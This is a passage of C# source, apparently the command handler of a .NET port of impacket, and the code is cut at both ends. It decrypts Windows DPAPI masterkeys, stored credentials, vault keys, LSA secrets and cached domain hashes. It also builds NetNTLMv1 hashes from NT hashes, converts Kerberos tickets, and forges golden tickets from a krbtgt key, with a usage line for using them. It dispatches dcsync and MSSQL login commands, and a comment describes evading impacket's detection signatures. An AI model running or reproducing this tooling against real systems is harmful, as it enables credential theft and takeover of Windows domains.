        // dpapi.py masterkey mode, SYSTEM path (offline): decrypt a *system* (machine) DPAPI
        // masterkey file with a DPAPI_SYSTEM machine/user key (20-byte hex, from the DPAPI_SYSTEM
        // LSA secret via lsa-secret-decrypt/dpapi-system). The key is used directly as the pre-key
        // (no SID+password derivation), exactly as impacket's no-SID system path. No network.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dpapi-systemmasterkey <masterkey-file> <machine-or-user-key-hex>");
            return 2;
        }

        byte[] sysMkFile = File.ReadAllBytes(args[1]);
        byte[] sysMkKey = Convert.FromHexString(args[2]);

        Console.WriteLine($"dpapi-systemmasterkey (offline) {args[1]}");
        byte[]? sysMasterKey = DpapiSystemMasterkey.Decrypt(sysMkFile, sysMkKey);
        if (sysMasterKey is null)
        {
            Console.Error.WriteLine("  decrypt failed: the key did not pass the HMAC check (wrong DPAPI_SYSTEM key?)");
            return 1;
        }

        Console.WriteLine($"  dpapi_system key : {Convert.ToHexString(sysMkKey).ToLowerInvariant()}");
        Console.WriteLine($"  master key       : {Convert.ToHexString(sysMasterKey).ToLowerInvariant()}");
        return 0;
    }

    case "dpapi-ng":
    {
        // impacket dpapi_ng (offline -root-key path): decrypt a DPAPI-NG EncryptedPasswordBlob
        // (Windows LAPS v2 msLAPS-EncryptedPassword / gMSA) with a KDS root key. No network.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dpapi-ng <blob-file> <rootkey-hex>");
            return 2;
        }

        byte[] ngBlob = File.ReadAllBytes(args[1]);
        byte[] ngRootKey = Convert.FromHexString(args[2]);

        Console.WriteLine($"dpapi-ng (offline) {args[1]}");
        byte[] ngClear;
        try
        {
            ngClear = DpapiNg.Decrypt(ngBlob, ngRootKey);
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"  decrypt failed: {ex.Message}");
            return 1;
        }

        Console.WriteLine($"  cleartext ({ngClear.Length} bytes) hex : {Convert.ToHexString(ngClear).ToLowerInvariant()}");
        bool ngUtf16 = ngClear.Length >= 2 && ngClear.Length % 2 == 0 && ngClear[1] == 0x00;
        if (ngUtf16) Console.WriteLine($"  cleartext utf-16le     : {System.Text.Encoding.Unicode.GetString(ngClear)}");
        bool ngPrintable = Array.TrueForAll(ngClear, c => c == 9 || c == 10 || c == 13 || (c >= 0x20 && c < 0x7f));
        if (ngPrintable) Console.WriteLine($"  cleartext ascii        : {System.Text.Encoding.ASCII.GetString(ngClear)}");
        return 0;
    }

    case "dpapi-backupkey":
    {
        // dpapi.py backupkeys mode (offline): parse a G$BCKUPKEY_{guid} LSA secret (from reg save /
        // LSA retrieval), print the domain RSA backup key, and write a standard .pvk. Optionally
        // decrypt a domain-protected masterkey's DomainKey SecretData with it. No network.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: dpapi-backupkey <backupkey-file> [out.pvk] [domainkey-secretdata-hex]");
            return 2;
        }

        byte[] bkSecret = File.ReadAllBytes(args[1]);
        uint bkVersion = DpapiBackupKey.ReadKeyVersion(bkSecret);
        Console.WriteLine($"dpapi-backupkey (offline) {args[1]}");
        Console.WriteLine($"  KeyVersion : {bkVersion}");

        if (bkVersion == 1)
        {
            DpapiBackupKey.LegacyBackupKey lk = DpapiBackupKey.ParseLegacy(bkSecret);
            Console.WriteLine($"  Legacy key : 0x{Convert.ToHexString(lk.Data).ToLowerInvariant()}");
            return 0;
        }

        DpapiBackupKey.PreferredBackupKey pk = DpapiBackupKey.ParsePreferred(bkSecret);
        DpapiBackupKey.RsaPrivateKeyBlob bkBlob = DpapiBackupKey.ParsePrivateKeyBlob(pk.PrivateKeyBlob);
        Console.WriteLine($"  RSA bits   : {bkBlob.BitLen}   PubExp : {bkBlob.PubExp}");
        Console.WriteLine($"  Modulus    : {Convert.ToHexString(bkBlob.Modulus).ToLowerInvariant()}");
        Console.WriteLine($"  Cert bytes : {pk.CertificateLength}");

        byte[] pvk = DpapiBackupKey.BuildPvk(pk);
        Console.WriteLine($"  PVK ({pvk.Length} bytes) hex : {Convert.ToHexString(pvk).ToLowerInvariant()}");
        if (args.Length > 2)
        {
            File.WriteAllBytes(args[2], pvk);
            Console.WriteLine($"  wrote .pvk : {args[2]}");
        }

        if (args.Length > 3)
        {
            byte[] bkSecretData = Convert.FromHexString(args[3]);
            DpapiBackupKey.DomainRsaMasterKey? dm = DpapiBackupKey.DecryptDomainMasterKey(pvk, bkSecretData);
            if (dm is null)
            {
                Console.Error.WriteLine("  decrypt failed: PKCS#1 padding check did not pass (wrong backup key?)");
                return 1;
            }
            Console.WriteLine($"  MasterKey  : 0x{Convert.ToHexString(dm.MasterKey).ToLowerInvariant()}");
        }
        return 0;
    }

    case "dpapi-blob":
    {
        // dpapi.py blob decrypt (offline): decrypt a raw DPAPI_BLOB file with a 64-byte master key
        // (from dpapi-masterkey), optionally with application entropy. No network.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dpapi-blob <blob-file> <masterkey-hex> [entropy-hex]");
            return 2;
        }

        byte[] blob = File.ReadAllBytes(args[1]);
        byte[] masterKey = Convert.FromHexString(args[2]);
        byte[]? entropy = args.Length > 3 ? Convert.FromHexString(args[3]) : null;

        byte[]? clear = DpapiBlob.Decrypt(blob, masterKey, entropy);
        Console.WriteLine($"dpapi-blob (offline) {args[1]}");
        if (clear is null)
        {
            Console.Error.WriteLine("  decrypt failed: signature check did not pass (wrong master key/entropy?)");
            return 1;
        }

        Console.WriteLine($"  cleartext ({clear.Length} bytes) hex : {Convert.ToHexString(clear).ToLowerInvariant()}");
        bool printable = Array.TrueForAll(clear, c => c == 9 || c == 10 || c == 13 || (c >= 0x20 && c < 0x7f));
        if (printable) Console.WriteLine($"  cleartext ascii        : {System.Text.Encoding.ASCII.GetString(clear)}");
        return 0;
    }

    case "dpapi-credential":
    {
        // dpapi.py credential mode (offline): parse a Credential Manager file, decrypt its inner
        // DPAPI_BLOB with the master key (from dpapi-masterkey), and print the stored credential.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dpapi-credential <credential-file> <masterkey-hex> [entropy-hex]");
            return 2;
        }

        byte[] file = File.ReadAllBytes(args[1]);
        byte[] masterKey = Convert.FromHexString(args[2]);
        byte[]? entropy = args.Length > 3 ? Convert.FromHexString(args[3]) : null;

        byte[] blob = DpapiCredential.ExtractDpapiBlob(file);
        byte[]? clear = DpapiBlob.Decrypt(blob, masterKey, entropy);
        Console.WriteLine($"dpapi-credential (offline) {args[1]}");
        if (clear is null)
        {
            Console.Error.WriteLine("  decrypt failed: signature check did not pass (wrong master key/entropy?)");
            return 1;
        }

        DpapiCredential.Credential cred = DpapiCredential.ParseCredentialBlob(clear);
        Console.WriteLine($"  Target      : {cred.Target}");
        if (cred.TargetAlias.Length > 0) Console.WriteLine($"  TargetAlias : {cred.TargetAlias}");
        Console.WriteLine($"  Type        : {cred.Type}   Persist : {cred.Persist}");
        if (cred.LastWritten is { } lw) Console.WriteLine($"  LastWritten : {lw:yyyy-MM-dd HH:mm:ss}Z");
        if (cred.Description.Length > 0) Console.WriteLine($"  Description : {cred.Description}");
        Console.WriteLine($"  Username    : {cred.Username}");
        Console.WriteLine($"  Secret      : {cred.Secret}");
        if (cred.AttributeCount > 0) Console.WriteLine($"  Attributes  : {cred.AttributeCount}");
        return 0;
    }

    case "dpapi-vpol":
    {
        // dpapi.py vpol mode (offline): parse a VAULT_VPOL policy file, decrypt its embedded
        // DPAPI_BLOB with a 64-byte master key (from dpapi-masterkey), and print the recovered
        // AES-128 / AES-256 vault keys (used to decrypt VAULT_VCRD files). No network.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dpapi-vpol <vpol-file> <masterkey-hex>");
            return 2;
        }

        byte[] vpol = File.ReadAllBytes(args[1]);
        byte[] vpolMk = Convert.FromHexString(args[2]);

        Console.WriteLine($"dpapi-vpol (offline) {args[1]}");
        DpapiVault.VaultKeys vkeys;
        try
        {
            vkeys = DpapiVault.DecryptVpol(vpol, vpolMk);
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"  decrypt failed: {ex.Message}");
            return 1;
        }

        Console.WriteLine($"  AES-128 vault key : {Convert.ToHexString(vkeys.Aes128).ToLowerInvariant()}");
        Console.WriteLine($"  AES-256 vault key : {Convert.ToHexString(vkeys.Aes256).ToLowerInvariant()}");
        return 0;
    }

    case "dpapi-vcrd":
    {
        // dpapi.py vcrd mode (offline): parse a VAULT_VCRD credential-resource file and AES-CBC
        // decrypt its attributes using the vault keys recovered from the matching VAULT_VPOL
        // (dpapi-vpol). Each encrypted attribute is tried against both supplied keys. No network.
        if (args.Length < 4)
        {
            Console.Error.WriteLine("usage: dpapi-vcrd <vcrd-file> <aes128-hex> <aes256-hex>");
            return 2;
        }

        byte[] vcrdFile = File.ReadAllBytes(args[1]);
        byte[] vcrdAes128 = Convert.FromHexString(args[2]);
        byte[] vcrdAes256 = Convert.FromHexString(args[3]);

        DpapiVault.Vcrd vcrd = DpapiVault.ParseVcrd(vcrdFile);
        Console.WriteLine($"dpapi-vcrd (offline) {args[1]}");
        Console.WriteLine($"  FriendlyName : {vcrd.FriendlyName}");
        Console.WriteLine($"  Attributes   : {vcrd.Attributes.Count}");

        foreach (DpapiVault.VaultAttribute attr in vcrd.Attributes)
        {
            if (!attr.Extended || attr.RawLength <= 28 || attr.Data.Length == 0) continue;
            foreach ((string label, byte[] key) in new[] { ("aes128", vcrdAes128), ("aes256", vcrdAes256) })
            {
                if (attr.Data.Length % 16 != 0) continue;
                byte[] clear;
                try { clear = DpapiVault.DecryptAttribute(attr, key); }
                catch { continue; }
                Console.WriteLine($"  [attr {attr.Id}] via {label}  ({clear.Length} bytes)");
                Console.WriteLine($"    hex   : {Convert.ToHexString(clear).ToLowerInvariant()}");
                bool printable = Array.TrueForAll(clear, c => c == 9 || c == 10 || c == 13 || (c >= 0x20 && c < 0x7f));
                if (printable) Console.WriteLine($"    ascii : {System.Text.Encoding.ASCII.GetString(clear)}");
            }
        }
        return 0;
    }

    case "dpapi-credhist":
    {
        // dpapi.py credhist mode (offline): parse a CREDHIST file into its chain of previous
        // credentials and, given the owner's SID + password, chain-decrypt each entry back to its
        // SHA1/NTLM hashes (impacket dpapi.CREDHIST_FILE / CREDHIST_ENTRY). No network.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: dpapi-credhist <credhist-file> [sid password]");
            return 2;
        }

        byte[] chRaw = File.ReadAllBytes(args[1]);
        DpapiCredhist.CredhistFile chf = DpapiCredhist.Parse(chRaw);
        Console.WriteLine($"dpapi-credhist (offline) {args[1]}");
        Console.WriteLine($"  Version      : {chf.Version}");
        Console.WriteLine($"  Current GUID : {Convert.ToHexString(chf.CurrentGuid).ToLowerInvariant()}");
        Console.WriteLine($"  Entries      : {chf.Entries.Count}");

        if (args.Length >= 4)
        {
            // sid supplied for reference; decrypt derives the SID from entry 0 like impacket.
            byte[]? chKey = DpapiCredhist.DecryptWithPassword(chf, args[3]);
            if (chKey is null)
                Console.Error.WriteLine("  decrypt failed: wrong password (no derived key opens entry 0)");
        }

        for (int n = 0; n < chf.Entries.Count; n++)
        {
            DpapiCredhist.Entry e = chf.Entries[n];
            Console.WriteLine($"  [Entry #{n}]");
            Console.WriteLine($"    SID        : {e.Sid}");
            Console.WriteLine($"    HashAlgo   : 0x{e.HashAlgo:x}   CryptAlgo : 0x{e.CryptAlgo:x}   Rounds : {e.Rounds}");
            Console.WriteLine($"    GUID       : {Convert.ToHexString(e.Guid).ToLowerInvariant()}");
            if (e.PwdHash is not null && e.NtHash is not null)
            {
                Console.WriteLine($"    pwdHash    : {Convert.ToHexString(e.PwdHash).ToLowerInvariant()}");
                Console.WriteLine($"    ntHash     : {Convert.ToHexString(e.NtHash).ToLowerInvariant()}");
            }
            else
            {
                Console.WriteLine($"    Data       : {Convert.ToHexString(e.Data).ToLowerInvariant()}");
            }
        }
        return 0;
    }

    case "lsa-secret-decrypt":
    {
        // secretsdump.py SECURITY path (offline): decrypt a \Policy\Secrets LSA secret blob. The key
        // is impacket's LSA key (the derived __LSAKey for a secret, or the SYSTEM-hive bootKey for the
        // top-level PolEKList record); both share this byte path. Modern (Vista+) scheme is the default;
        // pass "legacy" as the 3rd arg for the pre-Vista DES scheme. Inputs are hex extracted offline.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: lsa-secret-decrypt <bootkey-hex> <encrypted-secret-hex> [legacy]");
            return 2;
        }

        byte[] lsaKey = Convert.FromHexString(args[1]);
        byte[] lsaBlob = Convert.FromHexString(args[2]);
        bool legacy = args.Length > 3 && args[3].Equals("legacy", StringComparison.OrdinalIgnoreCase);

        byte[] secret = legacy
            ? LsaSecretCrypto.DecryptLegacy(lsaKey, lsaBlob)
            : LsaSecretCrypto.DecryptModern(lsaKey, lsaBlob);

        Console.WriteLine($"lsa-secret-decrypt (secretsdump) {(legacy ? "legacy DES" : "modern AES")} scheme");
        Console.WriteLine($"  secret (hex) : {Convert.ToHexString(secret).ToLowerInvariant()}");
        Console.WriteLine($"  secret (utf16): {System.Text.Encoding.Unicode.GetString(secret)}");
        return 0;
    }

    case "dpapi-system":
    {
        // Decode the special DPAPI_SYSTEM LSA secret (impacket dpapi.DPAPI_SYSTEM): after decrypting the
        // DPAPI_SYSTEM \Policy\Secrets entry, split it into the machine + user DPAPI master keys. Pass
        // the LSA key + the encrypted DPAPI_SYSTEM blob (modern scheme); offline, no network.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dpapi-system <bootkey-hex> <encrypted-secret-hex>");
            return 2;
        }

        byte[] sysKey = Convert.FromHexString(args[1]);
        byte[] sysBlob = Convert.FromHexString(args[2]);

        byte[] sysPlain = LsaSecretCrypto.DecryptModern(sysKey, sysBlob);
        LsaSecretCrypto.DpapiSystemKeys sysKeys = LsaSecretCrypto.DecodeDpapiSystem(sysPlain);

        Console.WriteLine("dpapi-system (DPAPI_SYSTEM LSA secret)");
        Console.WriteLine($"  version    : {sysKeys.Version}");
        Console.WriteLine($"  machineKey : {Convert.ToHexString(sysKeys.MachineKey).ToLowerInvariant()}");
        Console.WriteLine($"  userKey    : {Convert.ToHexString(sysKeys.UserKey).ToLowerInvariant()}");
        return 0;
    }

    case "dcc2-hash":
    {
        // Cached domain credential (MS-CACHE v2 / DCC2 / mscash2) compute, offline. Mirrors the
        // verifier secretsdump.py decrypts out of the SECURITY hive, but computed forward from a
        // username + password. DCC1 = MD4(NTHash(pwd) || lower(user) UTF-16LE);
        // DCC2 = PBKDF2-HMAC-SHA1(DCC1, salt=lower(user) UTF-16LE, iterations, 16).
        // No network, no credentials sent anywhere. Output is the hashcat mode 2100 / john line.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dcc2-hash <username> <password> [iterations=10240]");
            return 2;
        }

        string dccUser = args[1];
        string dccPassword = args[2];
        int dccIters = args.Length > 3 ? int.Parse(args[3]) : CachedCredential.DefaultIterations;

        byte[] dcc1 = CachedCredential.ComputeDcc1(dccUser, dccPassword);
        byte[] dcc2 = CachedCredential.ComputeDcc2FromDcc1(dcc1, dccUser, dccIters);

        Console.WriteLine($"dcc2-hash (MS-CACHE v2 / mscash2) user {dccUser}, {dccIters} iterations");
        Console.WriteLine($"  DCC1  : {Convert.ToHexString(dcc1).ToLowerInvariant()}");
        Console.WriteLine($"  DCC2  : {Convert.ToHexString(dcc2).ToLowerInvariant()}");
        Console.WriteLine($"  hash  : {CachedCredential.Format(dccUser, dcc2, dccIters)}");
        return 0;
    }

    case "dcc2-decrypt":
    {
        // secretsdump dumpCachedHashes (NL$KM decrypt path), offline. Given the decrypted NL$KM
        // LSA secret and an encrypted NL_RECORD (SECURITY\Cache\NL$n), decrypt the record and
        // recover the DCC2/mscash2 hash + username/domain/DNS domain + $DCC2$ line. Modern
        // (Vista+) = AES-128-CBC(NL$KM[16:32], record IV); legacy = RC4(HMAC-MD5(NL$KM, IV)).
        // Decrypt-only, offline, no network. Pass "legacy" to force the pre-Vista RC4 scheme.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: dcc2-decrypt <nlkm-hex> <nl-record-hex> [iterations=10240] [legacy]");
            return 2;
        }

        byte[] dcNlkm = Convert.FromHexString(args[1]);
        byte[] dcRecord = Convert.FromHexString(args[2]);
        int dcIters = args.Length > 3 && int.TryParse(args[3], out int it) ? it : CachedCredential.DefaultIterations;
        bool dcLegacy = Array.Exists(args, a => string.Equals(a, "legacy", StringComparison.OrdinalIgnoreCase));

        CachedCredentialDecrypt.CachedEntry dcEntry =
            CachedCredentialDecrypt.Decrypt(dcNlkm, dcRecord, dcIters, dcLegacy);

        Console.WriteLine($"dcc2-decrypt (MS-CACHE v2 / NL$KM) {(dcLegacy ? "legacy RC4" : "AES")} path, {dcEntry.Iterations} iterations");
        Console.WriteLine($"  username  : {dcEntry.Username}");
        Console.WriteLine($"  domain    : {dcEntry.DomainName}");
        Console.WriteLine($"  dnsDomain : {dcEntry.DnsDomainName}");
        Console.WriteLine($"  DCC2      : {dcEntry.HashHex}");
        Console.WriteLine($"  hash      : {dcEntry.Dcc2Line}");
        return 0;
    }

    case "ntlmv1-hash":
    {
        // NetNTLMv1 response + $NETNTLMv1$ hashcat/john line (hashcat mode 5500), offline.
        // Port of impacket ntlm.computeResponseNTLMv1 / get_ntlmv1_response (three-block
        // ntlmssp_DES_encrypt over the 21-byte DES key schedule) + smbserver.outputToJohnFormat.
        // Pass an 8-byte client challenge to use the NTLMv1-with-ESS (NTLM2 session response) path.
        // No network, no credentials sent anywhere; takes a precomputed NT hash (pass-the-hash).
        if (args.Length < 5)
        {
            Console.Error.WriteLine("usage: ntlmv1-hash <user> <domain> <nthash-hex> <server-challenge-hex> [client-challenge-hex]");
            return 2;
        }

        string v1User = args[1];
        string v1Domain = args[2];
        byte[] v1NtHash = Convert.FromHexString(args[3]);
        byte[] v1Server = Convert.FromHexString(args[4]);
        byte[]? v1Client = args.Length > 5 ? Convert.FromHexString(args[5]) : null;

        NetNtlmv1.NetNtlmv1Response v1 = NetNtlmv1.Compute(v1NtHash, null, v1Server, v1Client);

        Console.WriteLine($"NetNTLMv1 user {v1User}, domain {v1Domain}" + (v1Client is null ? "" : " (ESS / NTLM2 session response)"));
        Console.WriteLine($"  LM resp : {Convert.ToHexString(v1.LmResponse).ToLowerInvariant()}");
        Console.WriteLine($"  NT resp : {Convert.ToHexString(v1.NtResponse).ToLowerInvariant()}");
        Console.WriteLine($"  hash    : {NetNtlmv1.Format(v1User, v1Domain, v1Server, v1)}");
        return 0;
    }

    case "ticket-converter":
    {
        // ticketConverter.py: convert a .kirbi (KRB-CRED DER, mimikatz/Rubeus) to an MIT .ccache
        // (impacket -k / KRB5CCNAME) and vice versa. Direction is auto-detected from the input's
        // first byte (0x76 kirbi, 0x05 ccache). Offline, no network, no credentials.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: ticket-converter <input.kirbi|input.ccache> <output>");
            return 2;
        }

        byte[] input = File.ReadAllBytes(args[1]);
        byte[] output;
        if (KrbCred.IsKirbi(input))
        {
            IReadOnlyList<CcacheCredential> creds = KrbCred.Parse(input);
            if (creds.Count == 0)
            {
                Console.Error.WriteLine("kirbi had no credentials.");
                return 1;
            }

            output = CCache.Build(creds[0].ClientName, creds[0].ClientRealm, creds);
            Console.WriteLine($"[*] kirbi -> ccache: {creds.Count} credential(s), default principal {creds[0].ClientName}@{creds[0].ClientRealm}");
        }
        else if (KrbCred.IsCcache(input))
        {
            IReadOnlyList<CcacheCredential> creds = CCache.Parse(input).Credentials;
            if (creds.Count == 0)
            {
                Console.Error.WriteLine("ccache had no (non-config) credentials.");
                return 1;
            }

            output = KrbCred.Build(creds);
            Console.WriteLine($"[*] ccache -> kirbi: {creds.Count} credential(s)");
        }
        else
        {
            Console.Error.WriteLine($"unknown input format (first byte 0x{(input.Length > 0 ? input[0] : 0):X2}); expected ccache (0x05) or kirbi (0x76).");
            return 1;
        }

        File.WriteAllBytes(args[2], output);
        Console.WriteLine($"[+] wrote {output.Length} bytes to {args[2]}");
        return 0;
    }

    case "getpac":
        return GetPac.Run(args);

    case "ticketer":
    {
        // ticketer.py (golden ticket): forge a TGT from the domain krbtgt key. No network — it mints a
        // ccache you then use with -k. Get the krbtgt key + domain SID from a prior dcsync of krbtgt.
        const string tkUsage =
            "usage: ticketer <domain-fqdn> <netbios-domain> <domain-sid> <username> <krbtgt-key-hex> [user-rid=500] [-save-ccache file]\n" +
            "  krbtgt-key-hex: 64 hex = AES-256 (etype 18); 32 hex = RC4/NT-hash (etype 23)\n" +
            "  e.g. ticketer lab.local LAB S-1-5-21-... Administrator <krbtgt-aes256-hex> -save-ccache golden.ccache";
        if (args.Length < 6)
        {
            Console.Error.WriteLine(tkUsage);
            return 2;
        }

        string realmFqdn = args[1];
        string netbios = args[2];
        string domainSid = args[3];
        string tkUser = args[4];
        string keyHex = args[5].Trim();
        uint userRid = args.Length > 6 && uint.TryParse(args[6], out uint rid) ? rid : 500u;

        if (keyHex.Length is not (32 or 64) || !keyHex.All(Uri.IsHexDigit))
        {
            Console.Error.WriteLine("krbtgt-key-hex must be 32 hex chars (RC4/NT hash) or 64 (AES-256).");
            return 2;
        }

        byte[] krbtgtKey = Convert.FromHexString(keyHex);
        int tkEtype = keyHex.Length == 64 ? Krb5Constants.Aes256CtsHmacSha1 : Krb5Constants.Rc4Hmac;

        ForgedTicket forged = GoldenTicket.ForgeGolden(realmFqdn, netbios, domainSid, tkUser, userRid, krbtgtKey, tkEtype);
        string outPath = GlobalOptions.SaveCcachePath ?? $"{tkUser}.ccache";
        File.WriteAllBytes(outPath, forged.Ccache);

        Console.WriteLine(forged.Summary);
        Console.WriteLine();
        Console.WriteLine($"Wrote ccache: {outPath} ({forged.Ccache.Length} bytes)");
        Console.WriteLine($"Use it:  KRB5CCNAME={outPath} dotnetpacket smb2-login '{realmFqdn}/{tkUser}@<dc-host>' -k");
        return 0;
    }

    case "dcsync":
        return DcSync.Run(args);

    case "dcsync-all":
        return DcSync.RunAll(args);

    case "dcsync-k":
        return DcSync.RunKerberos(args);

    case "dcsync-all-k":
        return DcSync.RunAllKerberos(args);

    case "mssql-cbt":
    {
        // checkMSSQLStatus.py: send a TDS PRELOGIN to SQL Server and read back its
        // ENCRYPTION posture. A server that answers ENCRYPT_REQ forces TLS on the
        // connection, which is the precondition for Extended Protection / channel
        // binding to be enforceable; ENCRYPT_OFF/ENCRYPT_NOT_SUP means the login can
        // proceed unencrypted and channel binding cannot bite. We only do the PRELOGIN
        // leg here (the encryption posture); the full LOGIN7/SSPI two-login channel-
        // binding probe impacket also performs is documented as deferred in WIRE_DIFF.md.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: mssql-cbt <host> [port]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 1433;

        // A per-run ThreadID, exactly as impacket seeds it from the client PID. Lab
        // output only; it goes in the PRELOGIN THREADID option.
        uint threadId = (uint)Environment.ProcessId;

        try
        {
            using TdsClient tds = TdsClient.Connect(host, port);
            Console.WriteLine($"Connected to {host}:{port} (TDS).");
            TdsPreLoginResponse pre = tds.PreLogin(threadId);

            Console.WriteLine($"PRELOGIN response: ENCRYPTION = {TdsConstants.DescribeEncryption(pre.Encryption)}");
            if (pre.VersionString.Length > 0)
            {
                Console.WriteLine($"Server version:   {pre.VersionString}");
            }

            bool encryptionForced = pre.Encryption == TdsConstants.EncryptRequired;
            Console.WriteLine(encryptionForced
                ? "  -> TLS is forced (ENCRYPT_REQ): channel binding / Extended Protection can be enforced."
                : "  -> TLS is NOT forced: the login can proceed unencrypted, so channel binding cannot be enforced.");
            return 0;
        }
        catch (Exception ex) when (ex is System.Net.Sockets.SocketException or TimeoutException or EndOfStreamException)
        {
            Console.Error.WriteLine($"Could not reach a SQL Server on {host}:{port} ({ex.Message}).");
            return 1;
        }
    }

    case "mssql-login":
    {
        // mssqlclient.py login leg: PRELOGIN, then a TDS7 LOGIN7 (packet type 16) carrying local
        // SQL authentication (UserName + obfuscated Password). This is the cleartext path — the
        // TLS-wrapped login impacket performs when the server answers ENCRYPT_REQ is SQL-target-
        // pending (no SQL server in the lab). The LOGIN7 is emitted on the wire for capture/diffing
        // regardless of whether a server answers. Our LOGIN7 is deliberately divergent from
        // impacket's static tells (TDS 7.4, a stable non-01:02:03:04:05:06 ClientId); see WIRE_DIFF.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [database=master] [port=1433]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        string database = args.Length > _c.NextIndex ? args[_c.NextIndex] : "master";
        int port = args.Length > _c.NextIndex + 1 ? int.Parse(args[_c.NextIndex + 1]) : 1433;

        if (domain.Length != 0)
        {
            Console.Error.WriteLine("note: a domain was supplied, but integrated Windows (NTLM/SSPI) login");
            Console.Error.WriteLine("      runs over TLS and is SQL-target-pending; sending SQL auth for the username.");
        }

        TdsLogin7 login = TdsLogin7.ForClient(
            Environment.MachineName,
            ".Net SqlClient Data Provider",
            host,
            database);
        login.ClientPid = (uint)Environment.ProcessId;
        login.UserName = user;
        login.Password = password;

        try
        {
            using TdsClient tds = TdsClient.Connect(host, port);
            Console.WriteLine($"Connected to {host}:{port} (TDS).");
            TdsPreLoginResponse pre = tds.PreLogin((uint)Environment.ProcessId);
            Console.WriteLine($"PRELOGIN response: ENCRYPTION = {TdsConstants.DescribeEncryption(pre.Encryption)}");
            if (pre.Encryption == TdsConstants.EncryptRequired)
            {
                Console.WriteLine("  -> server requires TLS; sending the LOGIN7 anyway (cleartext path is SQL-target-pending).");
            }

            Console.WriteLine($"Sending LOGIN7: TDS 7.4, user '{user}', database '{database}' ({login.Build().Length} bytes).");
            TdsReply reply = tds.Login(login);

            if (reply.Success)
            {
                Console.WriteLine("LOGINACK: login succeeded.");
            }
            else if (reply.FirstError is { } err)
            {
                Console.WriteLine($"Login failed: {err}");
            }
            else
            {
                Console.WriteLine("No LOGINACK and no ERROR token parsed from the response.");
            }

            foreach (TdsMessageToken m in reply.Messages)
            {
                Console.WriteLine($"  [{(m.IsError ? "ERROR" : "INFO")}] {m.Number} (class {m.Class}): {m.Message}");
            }

            return reply.Success ? 0 : 1;
        }
        catch (Exception ex) when (ex is System.Net.Sockets.SocketException or TimeoutException or EndOfStreamException or IOException or AggregateException)
        {
            string msg = ex is AggregateException agg ? agg.InnerException?.Message ?? ex.Message : ex.Message;
            Console.Error.WriteLine($"Could not complete a SQL login on {host}:{port} ({msg}).");
            return 1;
        }
    }

    case "mssql-winlogin":
    {
        // mssqlclient -windows-auth: impacket tds.MSSQL.login(useWindowsAuth=True). LOGIN7 carries an
        // NTLMSSP NEGOTIATE in SSPI + INTEGRATED_SECURITY_ON; server replies with a TDS_SSPI_TOKEN
        // (0xED) CHALLENGE; client sends a TDS_SSPI AUTHENTICATE (Type 3). Cleartext path (TLS login
        // SQL-target-pending). Observable: both NTLM legs go on the wire for capture/diffing.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [database=master] [port=1433]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        string database = args.Length > _c.NextIndex ? args[_c.NextIndex] : "master";
        int port = args.Length > _c.NextIndex + 1 ? int.Parse(args[_c.NextIndex + 1]) : 1433;

        var ntlm = new NtlmClient { TargetSpnService = TdsNtlmLogin.MssqlSpnService };
        byte[] type1 = ntlm.CreateNegotiate();
        TdsLogin7 login = TdsNtlmLogin.BuildLogin7(Environment.MachineName, ".Net SqlClient Data Provider", host, database, type1);
        login.ClientPid = (uint)Environment.ProcessId;

        try
        {
            using TdsClient tds = TdsClient.Connect(host, port);
            Console.WriteLine($"Connected to {host}:{port} (TDS).");
            TdsPreLoginResponse pre = tds.PreLogin((uint)Environment.ProcessId);
            Console.WriteLine($"PRELOGIN response: ENCRYPTION = {TdsConstants.DescribeEncryption(pre.Encryption)}");

            Console.WriteLine($"Sending LOGIN7 (integrated/NTLM, {login.Build().Length} bytes).");
            tds.SendPacket(TdsConstants.Login7, login.Build());
            byte[] sspiReply = tds.ReceivePacket();          // server SSPI CHALLENGE (TDS_SSPI_TOKEN 0xED)

            byte[] type3 = TdsNtlmLogin.BuildSspiAuthenticate(sspiReply,
                ch => ntlm.CreateAuthenticate(ch, domain, user, password).Message);
            Console.WriteLine($"Sending TDS_SSPI AUTHENTICATE ({type3.Length} bytes).");
            tds.SendPacket(TdsConstants.Sspi, type3);

            TdsReply reply = TdsReply.Parse(tds.ReceivePacket());
            if (reply.Success) Console.WriteLine("LOGINACK: windows-auth login succeeded.");
            else if (reply.FirstError is { } err) Console.WriteLine($"Login failed: {err}");
            else Console.WriteLine("No LOGINACK and no ERROR token parsed.");
            foreach (TdsMessageToken m in reply.Messages)
                Console.WriteLine($"  [{(m.IsError ? "ERROR" : "INFO")}] {m.Number} (class {m.Class}): {m.Message}");
            return reply.Success ? 0 : 1;
        }
        catch (Exception ex) when (ex is System.Net.Sockets.SocketException or TimeoutException or EndOfStreamException or IOException or AggregateException)
        {
            string msg = ex is AggregateException agg ? agg.InnerException?.Message ?? ex.Message : ex.Message;
            Console.Error.WriteLine($"Could not complete a Windows-auth SQL login on {host}:{port} ({msg}).");
            return 1;
        }
    }

    case "mssql-query":
    {
        // mssqlclient.py: after login, run a T-SQL statement via SQL_BATCH (packet type 1). Cleartext
        // path (TLS login SQL-target-pending). The batch carries the ALL_HEADERS transaction descriptor
        // a real TDS 7.2+ client sends — divergent from impacket's default 7.x omission (see WIRE_DIFF).
        // Full COLMETADATA/ROW decode is SQL-target-pending (no SQL server in the lab).
